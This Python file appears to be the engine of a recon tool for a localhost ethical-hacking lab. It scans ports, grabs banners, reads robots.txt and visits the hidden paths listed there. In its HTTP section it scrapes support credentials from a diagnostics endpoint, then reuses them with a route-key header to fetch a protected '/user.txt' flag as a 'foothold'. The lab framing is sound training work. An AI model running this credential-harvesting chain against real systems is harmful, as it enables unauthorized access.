#!/bin/python

#!/usr/bin/env python3

from recon.core.logger import get_logger
from recon.core.state import StateManager
from recon.core.budget import RequestBudget
from recon.core.scheduler import Scheduler

from recon.evidence.ledger import RequestLedger
from recon.evidence.normalize import Normalizer

from recon.discovery.dns import DNSDiscovery
from recon.discovery.ports import PortDiscovery
from recon.discovery.wildcard import WildcardDetector
from recon.discovery.tls import TLSDiscovery
from recon.discovery.fingerprint import FingerprintDiscovery
from recon.discovery.vhost import VHostDiscovery

from recon.scope.validator import ScopeValidator
from recon.models import Asset
from recon.evidence.manifest import Manifest
from recon.discovery.services import ServiceDiscovery
from recon.discovery.banner import BannerDiscovery

from recon.runtime.loader import RuntimeLoader
from recon.discovery.classifier import ServiceClassifier
from recon.discovery.text import TextAdapter
from recon.parsers.commands import CommandParser
from recon.parsers.route import RouteParser
from recon.discovery.web import WebDiscovery
from recon.parsers.robots import RobotsParser
from recon.parsers.diagnostics import DiagnosticsParser
from pathlib import Path
from recon.core.worker import WorkerPool

from recon.core.ratelimiter import RateLimiter

class ReconEngine:

    def __init__(self, scope_file, rate=25):
        
        self.rate = rate
        self.limiter = RateLimiter(rate)
        self.logger = get_logger()

        self.state = StateManager()
        self.state.load()
        
        checkpoint = self.state.state["discovered"]

        self.route_info = checkpoint.get("route")
        self.support = checkpoint.get("credentials")
        self.hidden_paths = checkpoint.get("hidden_paths", [])

        self.budget = RequestBudget()
        self.ledger = RequestLedger()
        self.scheduler = Scheduler()

        self.scope = ScopeValidator()
        self.scope.load(scope_file)

        self.dns = DNSDiscovery()
        self.ports = PortDiscovery(
            self.scope,
            self.limiter,
        )
        self.wildcard = WildcardDetector()
        self.tls = TLSDiscovery()
        self.fingerprint = FingerprintDiscovery()
        self.vhost = VHostDiscovery()
        self.manifest = Manifest()
        self.services = ServiceDiscovery()
        self.banner = BannerDiscovery()
        self.runtime = RuntimeLoader(
            "../EVIDENCE PACK/ethical-hacking-stage-5-shared-b1/evidence/lab-runtime/assignment.json"
        ).load()
        self.classifier = ServiceClassifier()
        self.text = TextAdapter()
        self.command_parser = CommandParser()
        self.route_parser = RouteParser()
        self.normalizer = Normalizer()
        self.web = WebDiscovery(self.limiter)
        self.robots = RobotsParser()
        self.diagnostics = DiagnosticsParser()
        self.pool = WorkerPool(workers=4)
        
        
    def _collect_banner(self, item):

        banner = self.banner.collect(
            item["host"],
            item["port"],
        )

        return item, banner

    def _classify_service(self, item):

        return self.classifier.classify(
            item["host"],
            item["port"],
        )

    def run(self):

        self.logger.info("Recon Engine initialized.")
        
        self.state.set_runtime(self.runtime)
        self.state.save()

        if self.state.state["completed"]:

            self.logger.info(
                f"Resuming assessment ({len(self.state.state['completed'])} completed tasks)"
            )

        else:

            self.logger.info(
                "Starting new assessment."
            )

        self.budget.consume()
        
        self.state.set_budget(
            self.budget.remaining()
        )

        self.state.save()

        self.logger.info(
            f"Remaining request budget: {self.budget.remaining()}"
        )

        self.ledger.record(
            "127.0.0.1",
            19271,
            "tcp",
            "startup",
            "allowed",
        )
        """for port in self.runtime.authorized_ports:

            service = self.classifier.classify(
                self.runtime.bind_address,
                port,
            )

            if service["protocol"] == "text":

                self.scheduler.add(
                    ("text", port)
                )

            elif service["protocol"] == "http":

                self.scheduler.add(
                    ("http", port)
                )"""
        self.scheduler.add("dns")
        self.scheduler.add("ports")
        self.scheduler.add("http")
        self.scheduler.add("tls")
        self.scheduler.add("fingerprint")
        self.scheduler.add("vhost")

        while not self.scheduler.empty():

            task = self.scheduler.next()
            if self.state.is_completed(task):

                self.logger.info(
                    f"Skipping completed task: {task}"
                )

                continue

            self.state.set_current_task(task)

            self.state.save()

            self.logger.info(
                f"Running task: {task}"
            )

        ####################################################
        # DNS
        ####################################################

            if task == "dns":

                result = self.dns.resolve("localhost")

                self.logger.info(result)

                self.state.mark_complete(task)
                self.state.save()

        ####################################################
        # PORT DISCOVERY
        ####################################################

            elif task == "ports":

                allowed_ports = self.scope.allowed_ports("127.0.0.1")

                discovered = self.ports.scan(
                    "127.0.0.1",
                    allowed_ports,
                )
                
                self.logger.info(discovered)
                
                results = self.pool.run(
                    self._collect_banner,
                    discovered,
                )

                for item, banner in results:
                    
                        
                    

                    

    

    

                    asset = Asset(
                        observed_at=Asset.now(),
                        host=item["host"],
                        port=item["port"],
                        protocol="tcp",
                        service="unknown",
                        source_tool="internal",
                        source_file="runtime",
                        confidence="high",
                        notes="port discovery",
                        banner=banner["banner"],
                    )
                    
                    self.normalizer.add(asset)

                    self.state.save_service({
                        "host": item["host"],
                        "port": item["port"],
                    })

                    self.state.save()

                    self.logger.info(asset.to_dict())

                self.state.mark_complete(task)
                self.state.save()
            
         ####################################################
         # SERVICE CLASSIFICATION
         ####################################################

                services = self.pool.run(
                    self._classify_service,
                    discovered,
                )

                for service in services:

                    self.logger.info(f"Classifier result: {service}")

                    if service["protocol"] != "text":
                        continue

                    host = service["host"]
                    port = service["port"]

                    self.logger.info(
                        f"Text service discovered on {port}"
                    )

                    caps = self.text.caps(
                        host,
                        port,
                    )

                    self.logger.info(caps)

                    parsed = self.command_parser.parse(
                        caps["response"]
                    )

                    self.logger.info(parsed)

                    if "ROUTE" in parsed["commands"]:

                        route = self.text.route(
                             host,
                             port,
                        )

                        self.logger.info(route)

                        info = self.route_parser.parse(
                            route["response"]
                        )

                        self.logger.info(info)

                        self.route_info = info
                        self.state.save_route(info)
                        self.state.save()
        ####################################################
        # HTTP
        ####################################################
            
            elif task == "http":

                if self.route_info is None:

                    self.logger.info(
                        "No route discovered."
                    )

                    self.state.mark_complete(task)
                    self.state.save()

                    continue


                response = self.web.get(

                    host="127.0.0.1",

                    port=19271,

                    path="/",

                    headers={
                        "Host": self.route_info["virtual_host"],
                    },

                )

                self.logger.info(
                    f"HTTP {response['status']}"
                )

                self.logger.info(
                    response["headers"]
                )

                self.logger.info(
                    response["body"][:300]
                )
                
                robots = self.web.robots(
                    host="127.0.0.1",
                    port=19271,
                    virtual_host=self.route_info["virtual_host"],
                )

                self.logger.info(
                    f"robots.txt status: {robots['status']}"
                )

                paths = self.robots.parse(
                    robots["body"]
                )

                self.hidden_paths = paths
                self.state.save_hidden_paths(paths)

                self.state.save()

                #path

                raw_dir = Path("run/raw")
                raw_dir.mkdir(
                    parents=True,
                    exist_ok=True,
                )

                # Save robots.txt
                (raw_dir / "robots.txt").write_text(
                    robots["body"],
                    encoding="utf-8",
                )

                for path in self.hidden_paths:
                    if path == "/user.txt":
                        continue
                    self.logger.info(
                        f"Visiting {path}"
                    )

                    result = self.web.get(
                         host="127.0.0.1",
                         port=19271,
                         path=path,
                         headers={
                             "Host": self.route_info["virtual_host"],
                         },
                    )

                    self.logger.info(
                        f"{path} -> {result['status']}"
                    )

                    safe_name = path.strip("/")

                    if not safe_name:
                          safe_name = "index"
                    (raw_dir / f"{safe_name}.txt").write_text(
                        result["body"],
                        encoding="utf-8",
                    )

                    # Parse the diagnostics endpoint
                    if path == "/ops-diagnostics":

                        info = self.diagnostics.parse(
                            result["body"]
                        )

                        self.logger.info(info)

                        self.support = info
                        self.state.save_credentials(info)

                        self.state.save()

                    self.logger.info(
                        f"Hidden paths: {paths}"
                    )
               
                    
                    ####################################################
                    # AUTHORIZED FOOTHOLD REQUEST
                    ####################################################

                    if self.support is not None:

                        result = self.web.get(

                            host="127.0.0.1",

                            port=19271,

                            path="/user.txt",

                            headers={
                                "Host": self.route_info["virtual_host"],
                            },

                            username=self.support["support_user"],

                            password=self.support["support_password"],

                        )

                        self.logger.info(
                            f"user.txt auth -> {result['status']}"
                        )

                        if result["status"] == 403:

                            result = self.web.get(

                                host="127.0.0.1",

                                port=19271,

                                path="/user.txt",

                                headers={
                                    "Host": self.route_info["virtual_host"],
                                    "X-Route-Key": self.route_info["route_key"],
                                },

                                username=self.support["support_user"],

                                password=self.support["support_password"],

                            )

                            self.logger.info(
                                f"user.txt final -> {result['status']}"
                            )

                        if result["status"] == 200:

                            (raw_dir / "user.txt").write_text(

                                result["body"],

                                encoding="utf-8",

                            )

                            self.logger.info(
                                "Foothold obtained."
                            )
                            
                            self.logger.info(
                                "Saved foothold response to run/raw/user.txt"
                            )
                
                self.state.mark_complete(task)
                self.state.save()
            
            #
        ####################################################
        # TLS
        ####################################################

            elif task == "tls":

                result = self.tls.inspect(
                    "127.0.0.1",
                    443,
                )

                self.logger.info(result)

                self.state.mark_complete(task)
                self.state.save()

        ####################################################
        # FINGERPRINT
        ####################################################

            elif task == "fingerprint":

                assets = self.normalizer.records

                if not assets:

                    self.logger.info(
                        "No assets available for fingerprinting."
                    )

                else:

                    for asset in assets:

                        result = self.fingerprint.fingerprint(asset)

                        asset["technology"] = result["technology"]
                        asset["fingerprint_confidence"] = result["confidence"]

                        self.logger.info(
                            f"{asset['host']}:{asset['port']} -> {result['technology']}"
                        )

                self.state.mark_complete(task)
                self.state.save()

        ####################################################
        # VHOST
        ####################################################

            elif task == "vhost":

                results = self.vhost.enumerate("127.0.0.1")

                for result in results:

                    self.logger.info(result)

                self.state.mark_complete(task)
                self.state.save()

    ####################################################
    # Save normalized evidence
    ####################################################

        self.normalizer.save(
            "run/normalized/assets.json"
        )

    ####################################################
    # Build evidence manifest
    ####################################################

        self.manifest.add(
            "run/normalized/assets.json"
        )

        self.manifest.write(
            "run/manifest.json"
        )

        self.logger.info(
            "Normalized evidence saved."
        )

    ####################################################
    # Save checkpoint
    ####################################################

        self.state.save()

        self.logger.info(
            "Assessment complete."
        )
